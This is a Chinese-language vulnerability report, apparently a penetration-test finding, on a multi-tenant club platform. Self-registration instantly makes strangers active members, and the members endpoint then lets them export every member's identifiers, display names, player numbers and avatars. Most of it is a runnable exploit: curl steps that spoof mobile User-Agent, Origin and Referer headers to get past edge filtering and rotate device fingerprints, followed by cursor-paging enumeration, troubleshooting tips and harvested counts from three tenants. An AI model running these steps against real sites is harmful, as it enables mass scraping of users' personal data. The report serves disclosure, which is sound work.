# vipN 俱乐部租户站：自助注册即入会 + /v1/clubs/{id}/members 批量导出成员 PII

> 目标形态：`https://vipN.<platform>` 这类「每个俱乐部一个独立租户站」的多租户俱乐部平台。
> 示例主机记为 `vip57.example`，实际打点时替换为目标的租户域名。

## 0. 一句话

租户站自己的自助注册流（`POST /v1/register/admission` 领票 → `POST /v1/register`）把**任何陌生人的新账号直接归入该租户背后的生产俱乐部**，返回 `invite.result="club"`（没有 pending / approval 状态），`/v1/clubs/{club_id}/my-role` 立刻给出 `role=member, status=active`；随后对**普通 member 开放**的 `GET /v1/clubs/{club_id}/members` 会分页回吐该俱乐部全部成员的 `subject_id / display_name / player_no / avatar`。入会不需要邀请、审批、管理员确认，成员名册也不需要任何管理权限。

## 1. 前置条件

1. 能访问目标租户站（`https://vip57.example`）。出口需被源站放行。
2. **每个 `/v1/*` 请求三件头**，缺一即被边缘 nginx/CF 拦掉（表现为空响应 / 403）：
   - `User-Agent`：移动端 WebView 风格（iPhone 或 Android Chrome Mobile）
   - `Origin: https://vip57.example`
   - `Referer: https://vip57.example/`
   主机名必须与租户域名**逐字符一致**（写 apex 域名也会被挡）。
3. 每个租户使用**独立的 UA + device_fingerprint**。实测同一 `(IP, UA)` 在另一租户站注册，会命中已存在的账号并原样返回上一租户的 subject/token（全局去重），造成误判。
4. 无需账号 / 邀请码 / 手机 / 邮箱 / 验证码 / PoW。

## 2. 复现（四步）

### ① 领准入票（零门槛）

```bash
BASE=https://vip57.example
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1'
H=(-H "User-Agent: $UA" -H "Origin: $BASE" -H "Referer: $BASE/" -H "Content-Type: application/json")
RID="reg-$(openssl rand -hex 8)"; FP=$(openssl rand -hex 16)

curl -s "${H[@]}" -X POST "$BASE/v1/register/admission" \
  -d "{\"request_id\":\"$RID\",\"device_fingerprint\":\"$FP\"}"
```

```json
HTTP 201
{"expires_at":"2026-11-12T04:41:13Z","pow_bits":0,"ticket":"<ticket>"}
```

判据：`pow_bits == 0`（无算力门槛），且响应里没有验证码字段。

### ② 自助注册 —— 服务端直接把人塞进生产俱乐部

```bash
PW=$(openssl rand -hex 16)
curl -s "${H[@]}" -X POST "$BASE/v1/register" \
  -d "{\"username\":\"玩家<6位随机>\",\"password\":\"$PW\",\"device_fingerprint\":\"$FP\",\"screen\":\"390x844x3\",\"request_id\":\"$RID\",\"admission\":\"<ticket>\"}"
```

```json
HTTP 201
{
  "adapter": "practice",
  "invite": {"result": "club", "source": "none"},
  "roles": ["player"],
  "subject_id": "<新账号 subject_id>",
  "token": "<REDACTED>",
  "username": "玩家123456"
}
```

判据：`invite.result == "club"` —— 不是 `pending`、不是 `approval`，说明「注册」与「入会」是同一次操作，中间没有任何人工环节。

### ③ 确认在产俱乐部中的角色

```bash
curl -s "${H[@]}" -H "Authorization: Bearer <token>" \
  "$BASE/v1/clubs/<club_id>/my-role"
```

```json
HTTP 200
{"caps":["reports","members","agents_open","agents_rate","private_rooms","room_approval","bot_msg"],
 "me":{"club_id":"<club_id>","role":"member","status":"active","perms":[]}}
```

要点：
- `role=member`、`status=active`、`perms=[]` —— 是**普通成员**，不是 owner/admin。
- `caps` 对普通 member 恒返回这 7 项，但**只是前端展示用途**：实测普通 member 访问各项 cap 门禁端点均 403。**不要用 caps 判断提权成功**，这是本目标最容易误判的一处。

### ④ 批量读取成员名册（核心影响）

```bash
curl -s "${H[@]}" -H "Authorization: Bearer <token>" \
  "$BASE/v1/clubs/<club_id>/members?limit=5"
```

```json
HTTP 200
{
  "items": [
    {"club_id":"<club_id>","subject_id":"<他人subject_id>","role":"member","status":"active",
     "display_name":"玩家982165","player_no":14342,"avatar":"/v1/avatars/<id>"},
    {"club_id":"<club_id>","subject_id":"<他人subject_id>","role":"member","status":"active",
     "display_name":"app y H","player_no":13155,"avatar":"/v1/avatars/<id>"},
    "... 共 limit 条 ..."
  ],
  "next_cursor": "<cursor>",
  "total": 272
}
```

用 `next_cursor` 逐页翻，即可枚举 `total` 全量。

## 3. 判据链速查

| 观察点 | 正常预期 | 本目标实测 |
|---|---|---|
| `POST /v1/register/admission` | 需验证码/PoW/邀请 | 201，`pow_bits=0`，无验证码 |
| `POST /v1/register` 的 `invite.result` | `pending` / 需审批 | **`club`**（直接入会） |
| `GET /v1/clubs/{id}/my-role` | 新账号无俱乐部 → 403 | 200，`role=member,status=active` |
| `GET /v1/clubs/{id}/members` | 仅管理层可读 | **200，返回他人 PII + next_cursor** |
| `caps` 数组 | 与实际权限一致 | 对 member 恒 7 项但无实效（前端展示） |

## 4. 失败时的常见原因

- **空响应 / 403 / nginx 404**：缺移动端 UA，或 `Origin`/`Referer` 与租户 Host 不一致（主机名要逐字符一致）。
- **注册返回的 username/subject 不是新账号**：同一 `(IP, UA)` 被全局去重命中既有账号 → 换 UA + 新 `device_fingerprint`。
- **my-role 403**：`club_id` 取错。应从注册响应 / 前端状态里取该租户对应的 club_id，不要自行拼或从别处抄。
- **members 403**：先核对 token 所属 club 与请求路径里的 `club_id` 是否一致；`/members` 本身不在 cap 门禁内。
- **admission 票过期**：`expires_at` 很短，领票后立即注册，否则重新领。

## 5. 影响与边界

**可得**
- 任意自助注册者成为生产俱乐部 active member，并按页导出全量成员名册；
- `subject_id` 是**账号级稳定标识**，同时被用作该产品其他俱乐部接口的路径键 → 可直接拿去做针对个体的后续接口探测；
- 附带 `display_name`、`player_no`（顺序编号，可推算规模/排序）、`avatar`。

**未取得（负面对照）**
- 未拿到 owner/admin 角色；
- caps 门禁端点（reports/agents/private_rooms/room_approval/bot_msg）对普通 member 均 403；
- 跨 club 管理动作亦 403。

**定性**：入会零审批 + 成员 PII 可批量导出客观成立；「会员目录是否属于设计内」留待复核方判定。

## 6. 实测规模（三租户同构）

| 租户 | 注册后 role | `/members` total |
|---|---|---|
| 租户 A（最小站） | member / active | 17 |
| 租户 B | member / active | 970 |
| 租户 C（boss 俱乐部） | member / active | 272 |

均为注册后首屏即读到，未见请求频率限制。

## 7. 原始证据

`/opt/artex/data/tasks/22/i33150/`：`v13_*`、`v36_*`、`v57_*`、`v57b_*`（admission / register / my-role / members 的原始请求与响应报文）。

旁证：同一 `(IP, UA)` 在租户 C 注册时命中了租户 B 已建账号并被签发**新 host 上的 Bearer**，说明 vipN 系租户共享账号命名空间 —— 这一点既解释了「失败原因 2」的去重现象，也说明租户边界只是 host 级路由，不是账号隔离。
